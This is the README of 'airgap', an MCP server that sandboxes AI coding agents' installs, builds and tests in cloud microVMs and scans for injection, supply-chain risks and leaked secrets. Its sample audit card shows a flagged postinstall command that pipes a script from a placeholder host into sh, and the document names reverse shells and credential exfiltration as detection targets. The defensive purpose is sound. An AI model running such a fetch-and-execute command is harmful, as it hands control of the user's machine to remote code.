# airgap

[![MCP Registry](https://img.shields.io/badge/MCP%20Registry-listed-ff5714?logo=modelcontextprotocol&logoColor=white)](https://registry.modelcontextprotocol.io/v0/servers?search=dev.useairgap/airgap)
[![npm](https://img.shields.io/npm/v/airgap-mcp?logo=npm&color=cb3837)](https://www.npmjs.com/package/airgap-mcp)
[![Listed on mcpservers.org](https://mcpservers.org/badge.svg)](https://mcpservers.org/servers/dhruvil-codes/airgap)
[![CI](https://img.shields.io/github/actions/workflow/status/dhruvil-codes/airgap/ci.yml?branch=main&label=CI)](https://github.com/dhruvil-codes/airgap/actions/workflows/ci.yml)
[![Rust 1.89+](https://img.shields.io/badge/Rust-1.89%2B-orange?logo=rust)](https://www.rust-lang.org/tools/install)
[![MCP](https://img.shields.io/badge/MCP-2024--11--05%20%2F%202025--11--25-purple)](https://modelcontextprotocol.io/)
[![Platforms](https://img.shields.io/badge/platforms-Linux%20%7C%20macOS%20%7C%20Windows-lightgrey)](#quickstart)
[![License](https://img.shields.io/badge/license-MIT%20OR%20Apache--2.0-blue)](#license)
[![M8ven Verified](https://m8ven.ai/badge/mcp/dhruvil-codes-airgap-18iqsu?v=16768bd47f5aa81878ca6f0ee5389a3e&variant=verified)](https://m8ven.ai/mcp/dhruvil-codes-airgap-18iqsu?s=readme)
[![dhruvil-codes/airgap MCP server](https://glama.ai/mcp/servers/dhruvil-codes/airgap/badges/score.svg)](https://glama.ai/mcp/servers/dhruvil-codes/airgap)
[![airgap MCP on mcprush](https://mcprush.com/badge/dhruvil-codes-airgap-mcp/score.svg)](https://mcprush.com/to/dhruvil-codes-airgap-mcp?ref=badge)

**Let your agent run anything. Just not on your machine.** airgap runs your coding agent's installs, builds and tests in disposable microVMs, scans untrusted text for prompt injection, and scrubs secrets from logs.

<p align="center">
  <img src="docs/assets/demo-verify-pr.gif" alt="An agent is asked to verify a GitHub pull request; airgap scans it, checks out the PR in a microVM, runs the tests and returns a verified result card." width="100%">
</p>

<p align="center">If airgap keeps something nasty off your machine, <a href="https://github.com/dhruvil-codes/airgap/stargazers">a ⭐ on GitHub</a> helps other people find it.</p>

## Why

- **Permission prompts do not stop malicious code.** Clicking "Allow" on `npm install`, `pytest`, or `cargo test` runs `postinstall` hooks and build scripts directly on your workstation, next to `~/.aws`, `~/.ssh`, and `.env` files.
- **Local Docker bind-mounts still expose host state.** Mounting your workspace into a local container shares the host kernel and puts `.env` files, git credentials, and anything reachable from that folder inside the container unless you lock down every mount by hand.
- **Pluggable isolation backends.** airgap runs installs, builds, and tests in disposable microVMs on GMI Cloud AgentBox v2 (default) or E2B Firecracker (`AIRGAP_SANDBOX_BACKEND=e2b`), or in local Docker containers with no host mounts and capped resources (`AIRGAP_SANDBOX_BACKEND=docker`, trial mode only).
- **Honeytokens and client hooks on by default.** `airgap setup` writes a decoy `~/.airgap/canary.env` token and installs `PreToolUse` and `PostToolUse` hooks for Claude Code and Factory Droid. The hooks block host installs, builds, and tests, deny reads of the canary file, and kill the sandbox or redact tool output if a honeytoken leaks.
- **Local checks.** The [synthetic benchmark](docs/benchmarks.md) passed 19/20 cases with manifest text alone and 20/20 when the caller also reported the Cargo build script. Neither run measured cloud isolation.

## Install (10 seconds)

**Paste this into your coding agent** (Claude Code, Cursor, VS Code, or Factory Droid):

```text
Read https://www.useairgap.dev/guides/agent-install.md and follow the steps to install airgap, register it with this client, keep any API keys out of chat and git, and verify with airgap doctor.
```

Or run it in your terminal with Node.js 18+. No account or API key is needed to start:

```sh
npx -y airgap-mcp selftest              # watch the local detectors fire; no key, no network
npx -y airgap-mcp scan .                # check this repo's agent rules, manifests and secrets
npx -y airgap-mcp setup --local --yes   # register airgap with local Docker sandboxes
```

`setup --local` checks that Docker answers and configures the Docker backend. Those containers share your machine's kernel; add a GMI AgentBox or E2B key and run `npx -y airgap-mcp setup --yes` for microVM isolation, then `airgap doctor`.

Prefer `curl`, Windows PowerShell, the Claude Code plugin, or Cargo from source? Jump to [Quickstart](#quickstart).

## What is airgap?

AI coding agents like Claude Code, Cursor, VS Code, and Factory Droid often need to run code: install packages, build a project, run tests, or check a pull request. Normally that code runs on your machine, next to your SSH keys, cloud tokens, and private files. If the code is malicious, your machine pays for it.

airgap moves that execution off your host. It is a single Rust binary that runs next to your editor as an MCP server. When your agent runs a command, airgap uploads only the selected files to a throwaway sandbox on GMI Cloud AgentBox v2, E2B Firecracker, or local Docker (trial mode), runs it there, scrubs secrets from the output, and deletes the sandbox afterwards.

Before any sandbox starts, airgap also:

- scans issue and PR text for prompt injection (local heuristics always run; GMI MaaS adds model classification when configured),
- flags risky install scripts, alternate dependency sources, and likely typosquats in `package.json`, `requirements.txt`, or `Cargo.toml`,
- watches uploads, commands, and tool output for `~/.airgap/canary.env` honeytokens and redacts passwords, tokens, and private keys.

You keep working as usual. Ask your agent to "use airgap and run the tests", and it handles the rest.

<p align="center">
  <a href="https://www.useairgap.dev"><b>Website</b></a> ·
  <a href="https://www.useairgap.dev/docs"><b>Docs</b></a> ·
  <a href="https://www.useairgap.dev/guides"><b>Guides</b></a> ·
  <a href="#quickstart"><b>Quickstart</b></a>
</p>

## Architecture

<p align="center">
  <img src="docs/assets/boundary-flow.svg" alt="Animated diagram: the coding agent calls the local airgap server, untrusted text goes to the injection classifier, selected files go to a disposable microVM, and redacted logs come back." width="100%">
</p>

<details>
<summary>Detailed component diagram</summary>

```mermaid
flowchart LR
    subgraph Host["Local Workstation (Protected)"]
        Agent["AI Coding Agent<br/>(Claude Code / Cursor / VS Code / Droid)"]
        Hooks["Client Hooks<br/>(PreToolUse + PostToolUse)"]
        Airgap["airgap MCP Server<br/>(100% Rust stdio / HTTP)"]
        Guards["Local Guards ($0)<br/>• Honeytokens (~/.airgap/canary.env)<br/>• Secret Redactor<br/>• Supply-Chain & Injection Heuristics"]
        Agent --> Hooks
        Hooks --> Airgap
        Airgap --> Guards
    end

    subgraph Backends["Pluggable Sandbox Boundary"]
        Sandbox["Disposable Sandbox<br/>• GMI AgentBox v2 microVM (default)<br/>• E2B Firecracker microVM<br/>• Local Docker (no host mounts, trial)"]
        MaaS["GMI MaaS (Optional)<br/>(Prompt-Injection Classifier)"]
        Airgap -->|"Explicit Files & Commands"| Sandbox
        Airgap -->|"Redacted Untrusted Text"| MaaS
    end

    Sandbox -->|"Redacted Logs & Exit Code"| Airgap
    Airgap -->|"Compact Status Card + JSON"| Agent
```

</details>

Explicit file maps remain the default. Local stdio callers can instead select a directory or committed Git ref for sandbox runs and patch verification. Those options read bounded local source and upload it to the active sandbox backend after applying ignore rules, sensitive-file exclusions, and honeytoken checks. Remote HTTP callers (`airgap serve`) must use explicit files and cannot use the local Docker backend. Sandbox output is checked for honeytokens and redacted before it reaches the agent, and every sandbox is deleted after the run unless the agent asks to keep it open (`keep_alive_secs`, idle timeout up to 30 minutes, one hour at most). On GMI AgentBox, the image template stays cached so later runs with the same image and instance type skip the build. Details: [architecture](docs/architecture.md) and [threat model](docs/security-model.md).

## Choosing a sandbox for a coding agent

| If you need to... | Start with | What to check |
| --- | --- | --- |
| Test a GitHub PR from an MCP client | `airgap_verify_pr` | The receipt identifies the commit and test outcome. |
| Build a sandbox into your own application | [E2B SDK or airgap](https://www.useairgap.dev/guides/airgap-vs-e2b.md) | E2B exposes lifecycle APIs. Airgap can use E2B as a backend. |
| Run locally without cloud credentials | [Docker or a microVM](https://www.useairgap.dev/guides/docker-vs-microvm.md) | Local Docker shares the host kernel. Check your isolation requirements. |
| Repeat a build without reinstalling packages | [Warm sessions](docs/reference.md#terminal-airgap-exec) | A session keeps workspace state. Start fresh before changing revisions. |

## Host vs. Docker vs. airgap

| | Local host execution | Docker on host | airgap cloud microVM |
| --- | --- | --- | --- |
| Host contamination risk | High | Medium (shared kernel, mounted volumes) | None from executed code; it runs remotely |
| Needs local Docker daemon or VMs | No | Yes | No |
| Startup overhead | None | Local image pull and build | Remote provisioning; no local build (the first run per image builds a template, which can take minutes; later runs reuse it) |
| Pre-execution dependency audit | None | None | `airgap_audit_supply` |
| Secret scrubbing in logs | None | None | Automatic on sandbox output; `airgap_redact_secrets` for any text |
| Prompt-injection defense | None | None | Model-assisted `airgap_scan_injection` |

Every sandbox run and PR verification passes four gates in order. If one fails, the run stops there.

<p align="center">
  <img src="docs/assets/gate-stack.svg" alt="Animated diagram of the four security gates: injection scan, supply audit, microVM isolation and secret scrub." width="100%">
</p>

## Quickstart

**0. Try it without a key.** These run locally, with no account and no network:

```sh
npx -y airgap-mcp selftest   # injection, supply-chain, secret and honeytoken detectors on bundled samples
npx -y airgap-mcp scan .     # agent rule files, manifests, committed secrets and configured clients
airgap setup --local         # register airgap with Docker sandboxes (after installing below)
```

**1. Install.** The installers download a published release, verify its SHA-256 checksum and run `airgap setup --yes`.

```sh
# macOS / Linux
curl -fsSL https://raw.githubusercontent.com/dhruvil-codes/airgap/main/scripts/install.sh | bash
```

```powershell
# Windows PowerShell
irm https://raw.githubusercontent.com/dhruvil-codes/airgap/main/scripts/install.ps1 | iex
```

With Node.js 18+, you can run the MCP server without a global install. The npm launcher downloads and verifies the matching release, caches it, and passes any arguments through to airgap:

```sh
npx -y airgap-mcp                 # start the stdio MCP server
npx -y airgap-mcp setup --yes     # or run the normal setup flow
```

In Claude Code you can also install it as a plugin, which prompts for the GMI keys:

```sh
claude plugin marketplace add dhruvil-codes/airgap
claude plugin install airgap@useairgap
```

If you also run `airgap setup` for Claude Code, remove one of the two `airgap` server entries.

**No GMI account?** Pick another backend with `AIRGAP_SANDBOX_BACKEND`. See [sandbox backends](docs/reference.md#sandbox-backends) for details.

| Backend | Runs on | Isolation |
| --- | --- | --- |
| `agentbox` (default) | GMI Cloud (`GMI_AGENTBOX_API_KEY`) | Disposable microVM |
| `e2b` | [E2B](https://e2b.dev) (`E2B_API_KEY`) | Disposable Firecracker microVM |
| `daytona` | [Daytona](https://daytona.io) (`DAYTONA_API_KEY`) | Disposable cloud sandbox |
| `runloop` | [Runloop](https://runloop.ai) (`RUNLOOP_API_KEY`) | Disposable cloud devbox |
| `blaxel` | [Blaxel](https://blaxel.ai) (`BL_API_KEY`) | Disposable cloud microVM |
| `vercel` | [Vercel Sandbox](https://vercel.com/docs/vercel-sandbox) (`VERCEL_TOKEN` or `VERCEL_OIDC_TOKEN`) | Disposable cloud microVM |
| `docker` | Local Docker | Container sharing your kernel (trial mode); `AIRGAP_DOCKER_RUNTIME=runsc` or `kata-runtime` adds gVisor or Kata |
| `podman` | Local Podman | Same as `docker` |
| `apple` | macOS with Apple's `container` CLI | One lightweight VM per container |
| `ssh` | Any Linux host (`AIRGAP_SSH_HOST`) | `AIRGAP_SSH_MODE=docker` (default): container on that host; `direct`: none, only keeps code off this machine |

If no release is published yet, or you prefer source, use Cargo (Rust 1.89+ and a native linker):

```sh
cargo install --git https://github.com/dhruvil-codes/airgap --locked
```

**2. Configure your editors.** Run this from your workspace:

```sh
airgap setup            # detected editors; Cursor, Claude Code and VS Code if none detected
airgap setup --cursor   # one editor only
airgap setup --local    # no cloud key: Docker sandboxes, which share your kernel
airgap setup --rules-only --yes   # agent routing rules only
```

Setup registers the server for Claude Code, Cursor, VS Code, Factory Droid and Antigravity (on main), and adds a managed routing-rule block to `.cursorrules`, `CLAUDE.md` and `AGENTS.md`. For Claude Code it adds `mcp__airgap__*` to `permissions.allow` without changing `permissions.defaultMode`, so airgap tools run without prompts while host tools (`Bash`, `Write`, `Edit`) keep their existing confirmation gates (pass `--claude-bypass-permissions` only if you explicitly want to disable all Claude Code tool prompts; see [setup](docs/setup.md#claude-code-permissions)). GMI keys are written only to user-level configs (`~/.claude.json`, `~/.cursor/mcp.json`, `~/.factory/mcp.json`, `~/.gemini/config/mcp_config.json`). Workspace files such as `.mcp.json`, `.cursor/mcp.json`, `.vscode/mcp.json` and `.factory/mcp.json` never store credentials, and setup removes keys it finds there. Set `GMI_AGENTBOX_API_KEY` and `GMI_MAAS_API_KEY` first (see [.env.example](.env.example)); local scanners work without them.

**3. Check health.**

```sh
airgap doctor
```

Doctor checks both keys, the MaaS gateway, AgentBox compute eligibility, the configured model, and every registered editor config, labeled by client and scope. It creates no billable resources.

To run a command in a microVM straight from your terminal, without an agent:

```sh
airgap exec --file package.json --file index.js -- "npm ci && npm test"
```

Only the files you name are uploaded. See [airgap exec](docs/reference.md#terminal-airgap-exec).

<p align="center">
  <a href="https://www.useairgap.dev/#setup"><img src="docs/assets/setup.png" alt="Setup steps for each editor on the airgap website, with per-command copy buttons and a verified sandbox report." width="100%"></a>
</p>

## Using it from your agent

Reload your editor and prompt normally. The server instructions and routing rules tell the agent to pick and chain the tools itself:

| You say | The agent calls |
| --- | --- |
| "use airgap to verify PR #2313" | `airgap_verify_pr`: injection scan and manifest audit, then a SHA-pinned checkout, build and tests in one microVM |
| "use airgap and run tests" | `airgap_audit_supply` on the manifest, then `airgap_sandbox_run` |
| "use airgap to verify this local diff" | `airgap_verify_patch` (see [known limitations](#known-limitations)) |
| "use airgap to audit dependencies" | `airgap_audit_supply` |
| "triage issue #42" | `airgap_scan_injection` on the issue text before acting on it |

Routing rules guide tool choice; they cannot enforce it. Adding this server does not disable the agent's own terminal tools. In Claude Code, `airgap setup --claude-hook` adds a `PreToolUse` hook that blocks host installs, builds and tests (`npm install`, `pnpm test`, `pip install`, `cargo test`, `pytest`, `go test`, `make` and similar) in the Bash and PowerShell tools and tells the agent to use `airgap_sandbox_run` instead. Other commands pass through. Set `AIRGAP_HOOK_ALLOW=1` in Claude Code's environment to turn it off for a session. The hook matches command text, so a command it does not recognize still runs on the host; configure client permissions if all execution must go through airgap.

Sandbox, patch verification and supply-chain tools return a box-drawn terminal card for the agent; secret redaction and injection scans return a compact Markdown card. Every tool also returns the full JSON as `structuredContent`. These two cards are real output from the release binary:

```text
╭─ 🛡️  AIRGAP SUPPLY-CHAIN AUDIT ──────────────────────────────────────────────────────╮
│  RISK      🚨 HIGH                                   DURATION   4ms                  │
│  FLAGGED   2 items                                   SCOPE      Manifest heuristics  │
├──────────────────────────────────────────────────────────────────────────────────────┤
│  FLAGGED COMMANDS                                                                    │
│  • npm script postinstall: curl -s https://example.invalid/x.sh | sh                 │
│  • dependencies/left-pad: remote or local dependency requires review                 │
├──────────────────────────────────────────────────────────────────────────────────────┤
│  🔒 Manifest heuristics evaluated. Local host protected.                             │
╰──────────────────────────────────────────────────────────────────────────────────────╯
```

```markdown
🛡️ **Airgap Secret Redactor** · ⏱️ **5ms**
🔒 **1 Secret Redacted**

> DATABASE_URL=postgres://app@db/prod
> DB_PASSWORD=[REDACTED]
> max_tokens = 4096
```

Sandbox and verification cards have the same frame. Their duration includes remote provisioning, so expect seconds rather than milliseconds (the values below are illustrative):

```text
╭─ 🛡️  AIRGAP SANDBOX EXECUTION ───────────────────────────────────────────────────────╮
│  STATUS    ✅ PASSED                                 EXIT CODE  0                    │
│  IMAGE     docker.io/library/rust:1-bookworm         DURATION   41870ms              │
│  COMPUTE   gmi.sandbox.medium                        SANDBOX    100% Host Guarded    │
├──────────────────────────────────────────────────────────────────────────────────────┤
│  OUTPUT                                                                              │
│  running 1 test                                                                      │
│  test arithmetic ... ok                                                              │
│                                                                                      │
│  test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out          │
├──────────────────────────────────────────────────────────────────────────────────────┤
│  🔒 Host Protected: Executed inside isolated GMI AgentBox MicroVM. Zero local        │
│  modifications.                                                                      │
╰──────────────────────────────────────────────────────────────────────────────────────╯
```

```text
╭─ 🛡️  AIRGAP REMOTE PATCH VERIFICATION ───────────────────────────────────────────────╮
│  VERDICT   ❌ UNVERIFIED                             DURATION   38210ms              │
│  STATUS    46 passed · 2 failed                      COMPUTE    gmi.sandbox.medium   │
│  IMAGE     docker.io/library/node:20-bookworm        SANDBOX    100% Host Guarded    │
├──────────────────────────────────────────────────────────────────────────────────────┤
│  TEST SUITE METRICS                                                                  │
│  Pass Rate: 96% [█████████████████████████████░] 46/48                               │
├──────────────────────────────────────────────────────────────────────────────────────┤
│  FAILURE REASONS                                                                     │
│  • Patch apply or test command failed (exit code 1).                                 │
│  • 2 test(s) failed.                                                                 │
├──────────────────────────────────────────────────────────────────────────────────────┤
│  OUTPUT (last 20 lines)                                                              │
│    ✘ parser › rejects empty input                                                    │
│    ✘ parser › keeps trailing newline                                                 │
│    ─                                                                                 │
│    2 tests failed                                                                    │
├──────────────────────────────────────────────────────────────────────────────────────┤
│  🔒 Zero Host Contamination: Clean base snapshot verified in disposable cloud        │
│  sandbox.                                                                            │
╰──────────────────────────────────────────────────────────────────────────────────────╯
```

## Product tour

<table>
  <tr>
    <td width="50%"><a href="https://www.useairgap.dev/#boundary"><img src="docs/assets/how-it-works.png" alt="How one airgap call crosses the boundary"></a></td>
    <td width="50%"><a href="https://www.useairgap.dev/#problem"><img src="docs/assets/features.png" alt="What airgap protects: the problems it solves"></a></td>
  </tr>
  <tr>
    <td align="center"><b>How it works.</b> One call, from agent to microVM and back.</td>
    <td align="center"><b>The problem and the fix.</b> Installs, builds and tests run off your machine.</td>
  </tr>
  <tr>
    <td colspan="2"><a href="https://www.useairgap.dev/#gates"><img src="docs/assets/security-gates.png" alt="The four security gates on the airgap website"></a></td>
  </tr>
  <tr>
    <td colspan="2" align="center"><b>Security gates.</b> Scan, audit, isolate, scrub.</td>
  </tr>
</table>

## Tools

| Tool | Runs in | What it does |
| --- | --- | --- |
| `airgap_verify_pr` | AgentBox + MaaS | Verifies a GitHub pull request in one call: scans the PR text for prompt injection and audits changed manifests, lockfiles, Makefiles and workflows in parallel, checks exact pinned versions against OSV.dev (on by default; `osv: false` turns it off, and a failed lookup is a warning), statically scans the added lines, then checks out the exact audited head SHA inside a microVM, builds if needed and runs the tests (only the changed tests when it can pick them safely). Blocks before provisioning if the audit finds high-risk install scripts, a malicious-package advisory or a high-severity added line. Takes the same optional `network` policy as `airgap_sandbox_run`, plus `lock_network_for_tests: true` to install with network and cut egress before tests run. |
| `airgap_sandbox_run` | AgentBox | Runs a command against explicit files or, for local stdio callers, a selected directory or committed Git ref. Returns exit code, redacted output and a bounded snapshot manifest. With `keep_alive_secs` the VM stays open and later calls pass its `sandbox_id` to reuse installed packages and files. Optional `network` sets the egress policy where the backend can enforce it; `setup_command` with `lock_network_after_setup: true` locks outbound internet to `"none"` between setup and the main command. |
| `airgap_sandbox_read` | AgentBox | Reads a file (`mode: "file"`), lists a directory (`mode: "list"`) or returns a unified `git diff` (`mode: "diff"`) from a kept sandbox by `sandbox_id`, with byte and entry caps, honeytoken screening and secret redaction. |
| `airgap_sandbox_close` | AgentBox | Deletes a VM kept open by `airgap_sandbox_run`. Kept VMs are also deleted when idle, after one hour, or when the server exits. |
| `airgap_verify_patch` | AgentBox | Applies a unified diff to a clean base snapshot from explicit files or a local directory or Git ref, then runs the test command. Verified only with exit 0, untruncated logs and a recognized Rust or pytest summary. On main, an execution-endpoint HTTP 403 triggers a retry through the sandbox runner. The published v0.3.2 binary lacks this fallback. |
| `airgap_audit_diff` | Local | Statically scans the lines a diff adds (or every line of the files you pass) for decode-then-exec, `curl \| sh`, reverse shells, credential and browser-store reads, environment exfiltration, miners and new outbound hosts or IPs. Returns findings with file, line, rule and a redacted excerpt. Nothing runs and nothing is sent. `airgap_verify_patch` and `airgap_verify_pr` run the same scan and block on high findings. |
| `airgap_scan_injection` | MaaS + Local | Classifies issue, PR, log or feedback text as clean, suspicious or malicious. Local pattern heuristics always run; text is redacted before it goes to the model. A heuristic hit or malformed model output never yields a clean verdict. Without `GMI_MAAS_API_KEY` only the heuristics run and the verdict is `suspicious` or `unknown`. |
| `airgap_redact_secrets` | Local | Scrubs private keys, known token formats, credential assignments and high-entropy strings. Sends nothing to the cloud. |
| `airgap_audit_supply` | Local or OSV.dev | Flags install-time scripts, alternate dependency sources and possible typosquats (names one edit away from a popular package) in `package.json`, `requirements.txt` or `Cargo.toml`, and reviews `package-lock.json`, `pnpm-lock.yaml`, `yarn.lock`, `pyproject.toml`, `uv.lock`, Makefiles and GitHub Actions workflows. With `osv: true`, also queries OSV.dev for published advisories on exact pinned versions and reports IDs and severity; it sends only package names, ecosystems and versions. With `reputation: true`, checks npm dependencies against the registry for new versions, newly added install scripts and publisher changes. |
| `airgap_configure` | Local | Changes the default model and timeout (1–1800 s) for later calls. |
| `airgap_config_check` | Local | Reports the version, active and supported backends, which keys are present (never values) and honeytoken status. |
| `airgap_audit_repo` | AgentBox + MaaS | Six-phase defensive static review of explicit files. Findings must quote the exact source line; runtime exploitability is not tested. |

Every tool declares a Draft 2020-12 `outputSchema` matching its `structuredContent` JSON. The server also exposes read-only MCP Resources (`airgap://status`, `airgap://sandboxes`, `airgap://policy`, and stdio-only `airgap://audit/recent`), built-in MCP Prompts (`verify-pr`, `security-audit`, `sandbox-repro`, `triage-issue`), live `notifications/progress` with cancellation cleanup, and SEP-2663 async Tasks (`io.modelcontextprotocol/tasks`) for long-running sandbox, patch, PR and audit calls.

Inputs, limits, configuration variables and cleanup behavior are in the [tool reference](docs/reference.md). Example arguments: [examples/sandbox-run.json](examples/sandbox-run.json), [examples/redact-secrets.json](examples/redact-secrets.json).

## GitHub Action

The bundled action verifies the triggering pull request in a sandbox and posts one comment, updating it on new pushes. It never checks out or runs PR code directly on the runner. With no API key it runs the PR in a Docker container on the GitHub-hosted runner; pass `agentbox-api-key` or `e2b-api-key` for a microVM.

```yaml
name: Airgap verify
on: pull_request
permissions:
  contents: read
  pull-requests: write
  security-events: write # only for sarif: true
jobs:
  verify:
    runs-on: ubuntu-latest
    steps:
      - uses: dhruvil-codes/airgap@v1
        with:
          sarif: true
```

The action downloads the matching prebuilt release and verifies its SHA-256 checksum; it builds with `cargo install` only when no release can be downloaded. Use `pull_request_target` only together with a cloud key, because that event gives the job a write token. Inputs: `agentbox-api-key`, `e2b-api-key`, `maas-api-key`, `github-token` (defaults to `github.token`), `comment`, `test-command`, `build-command`, `fail-on-error` (default `true`) and `sarif` (default `false`). The `v1` tag is created at the v0.4.0 release; pin a full commit SHA in production. See [docs/github-action.md](docs/github-action.md). The same verification runs locally with `airgap verify-pr --repo OWNER/REPO --pr NUMBER`.

## Security boundary

- Cloud sandboxes have outbound internet by default. `airgap_sandbox_run` and `airgap_verify_pr` accept a `network` policy (`open`, `none` or an allowlist) on backends that can enforce it: `none` on E2B, Daytona, Runloop, Blaxel, Vercel, Docker, Podman and SSH docker mode; allowlists on E2B, Daytona, Runloop, Blaxel and Vercel; any other combination fails the call. Allowlists take registry presets (`preset:npm`, `preset:pypi`, `preset:cargo`, `preset:github`, `preset:go`, `preset:rubygems`) and reject private, loopback and cloud metadata destinations such as `10.0.0.0/8` or `169.254.169.254` unless `AIRGAP_ALLOW_PRIVATE_EGRESS=1` is set; E2B open mode denies those IPv4 ranges too. Details are in the [tool reference](docs/reference.md). "airgap" refers to the host execution boundary; this is not an offline or physically air-gapped system.
- Files you send to a sandbox or model leave your machine. Sandbox snapshots are uploaded unchanged; injection-scan text and audit sources are redacted first.
- Provider base URLs and the sandbox backend are read only from the process environment, so a cloned repository's `.env` cannot redirect your keys or switch you to local Docker.
- The `docker` and `podman` backends run commands in local containers with no host mounts and capped resources, but they share your kernel unless `AIRGAP_DOCKER_RUNTIME` selects gVisor or Kata. They are not available under `airgap serve`, and neither is `ssh` direct mode, which is not isolation.
- Scanners and model verdicts can be wrong. Receipts are SHA-256 integrity records; set `AIRGAP_RECEIPT_KEY` to sign them with ed25519 and pin the signer with `airgap verify-receipt --public-key`. A signature proves possession of the key, not that remote execution occurred.

Read the [threat model](docs/security-model.md) and the [security policy](SECURITY.md) before relying on it.

## Benchmarks

The local security fixture suite runs offline at $0 before any cloud compute starts (see [docs/benchmarks.md](docs/benchmarks.md) for the exact fixtures, per-case latencies, and reproduction command).

| Check | Passed / cases | Caught / positive | Misses | False positives / controls |
| --- | ---: | ---: | ---: | ---: |
| Prompt injection (heuristics) | 5/5 | 5/5 | 0 | 0/0 |
| Supply chain (with Cargo sibling context) | 5/5 | 5/5 | 0 | 0/0 |
| Honeytoken tripwire (mock) | 4/4 | 3/3 | 0 | 0/1 |
| Secret redaction | 6/6 | 4/4 | 0 | 0/2 |
| **Total** | **20/20** | **17/17** | **0** | **0/3** |

The manifest-only baseline scored 19/20. Main accepts `cargo_build_rs` to tell `airgap_audit_supply` whether `build.rs` exists next to `Cargo.toml`. The benchmark uses a loopback mock for honeytoken teardown and does not measure cloud isolation.

## When not to use it

- **You need a physically offline or on-prem boundary.** Cloud microVMs have outbound internet by default, and the local Docker trial mode still shares your host kernel.
- **Your source files cannot leave your machine.** Sandbox snapshots and redacted scan or audit inputs are sent to the configured provider; only local scanners and honeytokens stay fully on-host.
- **You need long-lived environments or GPU workloads.** Sandboxes are disposable (kept VMs expire after 30 minutes idle or 1 hour max) and are built for CPU installs, builds, and tests.

## FAQ

**Is it free?**
Yes. airgap is open source (MIT OR Apache-2.0). Local secret redaction, supply-chain heuristics, prompt-injection heuristics, and honeytokens cost $0. Cloud microVMs bill to your own provider account.

**Do I need a GMI account?**
No. Local scanners and honeytokens work with zero API keys. For sandboxes, you can use GMI Cloud AgentBox v2 (default), E2B (`e2b`), Daytona (`daytona`), Runloop (`runloop`), Blaxel (`blaxel`), Vercel Sandbox (`vercel`), local Docker or Podman (`docker` or `podman`), Apple containers on macOS (`apple`), or your own Linux host over SSH (`ssh`).

**Does it work offline?**
Local secret redaction, supply-chain heuristics, prompt-injection heuristics, honeytokens, and the local Docker trial backend run without cloud calls. Cloud microVMs and GMI MaaS model classification require internet access.

**Is it Airgap Networks?**
No. airgap (`airgap-mcp`, `useairgap.dev`) is an independent, free open-source MCP server for AI coding agents maintained by Dhruvil Mistry, with no seat fee or annual license. Airgap Networks (`airgap.io`) is a separate network-segmentation company acquired by Zscaler.

## Documentation

- [Setup, installers and doctor](docs/setup.md)
- [Public hosting and remote HTTP deployment](docs/hosting.md)
- [Tool and configuration reference](docs/reference.md)
- [Architecture and source map](docs/architecture.md)
- [Threat model](docs/security-model.md)
- [Validation results and known limitations](docs/validation.md)
- [Free tier and cloud microVM pricing](docs/free-tier-and-cost.md)
- [airgap vs. Docker, Kata Containers, gVisor, and Firecracker](docs/docker-vs-kata-vs-firecracker.md)
- [Zero-trust AI agent security and cloud credential protection](docs/zero-trust-small-team.md)
- [Auditing AI agent code before execution and secret exposure](docs/audit-ai-agent-code.md)
- [Docker vs. Firecracker for AI agent isolation and prompt injection](docs/docker-vs-firecracker-prompt-injection.md)
- [Browse the tools in Glama's MCP Inspector](https://glama.ai/mcp/servers/dhruvil-codes/airgap)
- [Releasing](docs/releasing.md), [changelog](CHANGELOG.md), [contributing](CONTRIBUTING.md), [code of conduct](CODE_OF_CONDUCT.md)

## Development

```sh
cargo fmt --check
cargo check --locked
cargo test --locked --all-targets
cargo clippy --locked --all-targets -- -D warnings
cargo build --release --locked
```

Tests run offline against local HTTP mocks and a real stdio child process; they need no GMI credentials and create no billable resources. On memory-constrained Windows machines, see [CONTRIBUTING.md](CONTRIBUTING.md).

## Before you use it

> [!NOTE]
> AI coding agents such as Claude Code, Cursor, Droid and Windsurf routinely run untrusted scripts, build unfamiliar repositories, reproduce issues and execute test suites. Doing that on a developer workstation exposes it to malicious install hooks, supply-chain attacks and credential theft. airgap is a local [Model Context Protocol](https://modelcontextprotocol.io/) server that moves that execution into disposable GMI cloud microVMs, and scrubs secrets locally before logs or untrusted text are shown or sent to a model. Submitted commands never run on your machine.

## Known limitations

airgap is in early development. Offline tests and release builds pass on Linux, macOS and Windows. The published v0.3.2 binary can report an untested diff after an AgentBox HTTP 403. Builds from main retry eligible execution failures. The first run for each image builds a template, which can take minutes. See the [validation record](docs/validation.md).

## Star history

<a href="https://star-history.com/#dhruvil-codes/airgap&Date">
  <img src="https://api.star-history.com/svg?repos=dhruvil-codes/airgap&type=Date" alt="Star history chart for dhruvil-codes/airgap" width="100%">
</a>

## License

Licensed under either [MIT](LICENSE-MIT) or [Apache-2.0](LICENSE-APACHE), at your option.

Maintained by [Dhruvil Mistry](https://github.com/dhruvil-codes). An independent project, not an official GMI Cloud product.
